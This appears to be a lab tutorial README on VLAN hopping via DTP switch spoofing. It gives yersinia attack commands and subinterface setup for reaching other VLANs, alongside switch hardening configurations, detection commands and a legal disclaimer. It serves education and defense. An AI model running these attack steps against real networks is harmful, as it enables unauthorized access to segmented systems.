# VLAN Hopping Attack - Switch Spoofing

A demonstration of VLAN hopping via DTP (Dynamic Trunking Protocol) switch spoofing attack for educational and authorized penetration testing purposes.

## 🔍 Overview

VLAN hopping is a Layer 2 network attack that exploits misconfigurations in VLAN implementations. Switch spoofing allows an attacker to negotiate a trunk link with a switch using DTP, gaining unauthorized access to multiple VLANs.

## ⚙️ Prerequisites

```bash
# Required tools
- Kali Linux or similar penetration testing distribution
- yersinia (DTP attack tool)
- tcpdump (traffic capture)
- ethtool (link verification)
- Cisco switch with DTP enabled (vulnerable configuration)
```

## 📦 Installation

```bash
# Update and install required packages
sudo apt update
sudo apt install -y yersinia tcpdump ethtool

# Verify installation
yersinia --help
```

## 🚀 Quick Start

### 1. Verify Network Connection

```bash
# Check interface status
ip link show eth0

# Verify link detection
sudo ethtool eth0 | grep "Link detected"
```

### 2. Launch Switch Spoofing Attack

**Method 1: Interactive Mode**
```bash
# Start Yersinia interactive interface
sudo yersinia -I

# Then:
# - Press 'd' for DTP
# - Press '1' for "Enable trunking"
# - Select interface eth0
```

**Method 2: Command Line**
```bash
# Direct DTP attack
sudo yersinia dtp -attack 1 -interface eth0
```

### 3. Verify Trunk Establishment

```bash
# Check for 802.1Q VLAN tags
sudo tcpdump -i eth0 -e vlan -c 20
```

### 4. Access Other VLANs

```bash
# Create VLAN subinterfaces
sudo ip link add link eth0 name eth0.20 type vlan id 20
sudo ip addr add 192.168.20.50/24 dev eth0.20
sudo ip link set dev eth0.20 up

# Test connectivity
ping -c 4 192.168.20.1
```

## 🎯 Attack Flow

```
1. Attacker connects to switch port (VLAN 10)
2. Yersinia sends DTP Desirable frames
3. Switch responds (if port in dynamic mode)
4. Trunk link established
5. Attacker gains access to all VLANs on trunk
```

## 🛡️ Defense Measures

### Disable DTP on Access Ports
```cisco
interface GigabitEthernet0/1
 switchport mode access
 switchport access vlan 10
 switchport nonegotiate
```

### Secure Trunk Ports
```cisco
interface GigabitEthernet0/24
 switchport mode trunk
 switchport nonegotiate
 switchport trunk allowed vlan 10,20,30
 switchport trunk native vlan 999
```

### Additional Hardening
```cisco
# Port security
switchport port-security
switchport port-security maximum 1
switchport port-security violation shutdown

# Disable unused ports
interface range GigabitEthernet0/10-20
 shutdown
 switchport mode access
```

## 🔬 Detection Methods

```bash
# Monitor DTP frames
sudo tcpdump -i eth0 -nn ether dst 01:00:0c:cc:cc:cc -vv

# Check for unexpected trunk ports
show interfaces trunk

# Monitor VLAN traffic
sudo tcpdump -i eth0 vlan
```

## 📊 Lab Setup

### Network Topology
- **Switch:** Cisco Catalyst with DTP enabled
- **Attacker:** Kali Linux VM (VLAN 10)
- **Targets:** Multiple VLANs (20, 30, 40)

### Vulnerable Switch Configuration
```cisco
# DO NOT use in production!
interface GigabitEthernet0/1
 switchport mode dynamic desirable
```

### Secure Configuration
```cisco
# Production-ready configuration
interface GigabitEthernet0/1
 switchport mode access
 switchport access vlan 10
 switchport nonegotiate
 spanning-tree portfast
 spanning-tree bpduguard enable
```

## ⚠️ Legal Disclaimer

**FOR EDUCATIONAL PURPOSES ONLY**

✅ **Authorized Use:**
- Personal lab environments
- Authorized penetration testing with written permission
- Security training and education

❌ **Prohibited:**
- Unauthorized network access
- Production systems without permission
- Any illegal activities

Unauthorized attacks violate computer fraud laws and can result in criminal prosecution.

## 📚 Key Commands Reference

```bash
# Verify connection
sudo ethtool eth0 | grep "Link detected"

# Launch attack (interactive)
sudo yersinia -I

# Launch attack (CLI)
sudo yersinia dtp -attack 1 -interface eth0

# Monitor DTP traffic
sudo tcpdump -i eth0 -nn ether dst 01:00:0c:cc:cc:cc

# Capture VLAN tags
sudo tcpdump -i eth0 -e vlan

# Create VLAN interface
sudo ip link add link eth0 name eth0.20 type vlan id 20
sudo ip addr add 192.168.20.50/24 dev eth0.20
sudo ip link set dev eth0.20 up

# Test VLAN access
ping 192.168.20.1
```

## 🎓 Learning Objectives

After completing this demonstration, you should understand:
- How DTP negotiates trunk links
- Why dynamic trunking is a security risk
- How to detect VLAN hopping attempts
- Proper switch port hardening techniques
- The difference between access and trunk ports

## 🔗 Resources

- [Cisco VLAN Security Best Practices](https://www.cisco.com/c/en/us/support/docs/lan-switching/8021q/17056-741-4.html)
- [Yersinia GitHub](https://github.com/tomac/yersinia)
- [Understanding 802.1Q](https://standards.ieee.org/standard/802_1Q-2018.html)

## 📝 License

MIT License - See LICENSE file for details

---

**Remember:** Use this knowledge ethically and legally. Always obtain proper authorization before testing network security.

**Version:** 1.0.0  
**Last Updated:** January 2026